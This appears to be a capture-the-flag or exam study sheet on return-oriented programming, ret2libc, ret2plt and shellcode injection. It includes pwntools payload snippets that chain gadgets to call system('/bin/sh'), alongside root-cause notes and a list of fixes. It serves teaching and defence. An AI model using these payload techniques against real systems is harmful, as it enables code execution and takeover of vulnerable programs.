# ROP basics, ret2libc, shellcode

## Calling a function with arguments (x86-64 SysV: rdi, rsi, rdx, rcx, r8, r9)
```bash
ROPgadget --binary vuln | grep -E 'pop rdi ; ret|: ret$'
```
```python
from pwn import *
e = ELF('./vuln'); r = ROP(e)
payload = b'A'*OFF + p64(r.find_gadget(['pop rdi','ret'])[0]) + p64(0xdeadbeef) + p64(e.sym['win'])
```

## ret2libc
1. Leak a libc address: `puts(puts@got)` via ROP → returns to `main`.
2. Compute base: `libc.address = leak - libc.sym['puts']` (identify libc with libc.rip / `libc-database`).
3. Second payload: `pop rdi; ret` → `next(libc.search(b'/bin/sh'))` → `ret` (align) → `libc.sym['system']`.
`ret2plt`: if the binary already imports `system`, call `e.plt['system']` with a `/bin/sh` string
from the binary (`next(e.search(b'/bin/sh'))`) — no leak needed (no PIE).

## Shellcode
NX disabled + known buffer address (no ASLR or leaked): `asm(shellcraft.sh())` + padding + address
of the buffer (NOP sled `\x90`). `context.arch='amd64'`.

## PIE / ASLR
Leak a code pointer (format string, partial overwrite) → base = leak − offset.

Template: `scripts/pwn/ret2win.py` (extend the `payload` line). Tool guide: [pwntools-gdb](../tools/pwntools-gdb.md).

## Why it happens
Same root cause as [ret2win](ret2win.md): a stack overflow gives control of the return address.
With NX (no executable stack) you can't run injected shellcode, so you **chain existing code
snippets** ("gadgets" ending in `ret`) to set registers and call `system("/bin/sh")` in libc. ASLR/PIE
only slow this down if something leaks an address.

## Fix
- Remove the overflow (bounded copies). Defence in depth: canaries, full ASLR + PIE, RELRO, CET/shadow
  stacks, seccomp.

**Explain it (exam)**: "Stack buffer overflow (CWE-121) exploited with ROP: overwrite the return address
with a chain `pop rdi; ret` → `"/bin/sh"` → `system` (ret2libc after leaking `puts@got`). Fix: bounded
copies; canaries/PIE/RELRO."
